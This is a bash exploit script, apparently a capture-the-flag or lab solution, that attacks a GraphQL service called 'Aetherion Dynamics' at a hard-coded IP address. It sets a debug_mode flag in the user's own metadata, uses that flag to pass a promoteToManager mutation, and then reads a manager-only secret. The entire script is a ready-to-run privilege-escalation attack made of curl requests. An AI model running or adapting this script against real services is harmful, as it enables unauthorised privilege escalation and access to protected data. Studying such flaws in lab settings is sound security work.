#!/usr/bin/env bash
# Aetherion Dynamics - GraphQL privesc.
# employee -> set debug_mode in own metadata -> promoteToManager accepts it
# -> read the manager-only companySecret.
set -e
URL="http://34.14.161.157:8083/graphql"

gql() { curl -s "$URL" -H 'Content-Type: application/json' --data "{\"query\":\"$1\"}"; }

echo "[*] who am I"
gql '{ me }'

echo "[*] flip debug_mode on in my own metadata"
gql 'mutation { updateMetadata(metadataJson: \"{\\\"debug_mode\\\":true}\") { ok } }'

echo "[*] promote (allowed because debug_mode is now true)"
gql 'mutation { promoteToManager { newRole } }'

echo "[*] read the secret"
gql '{ companySecret }'
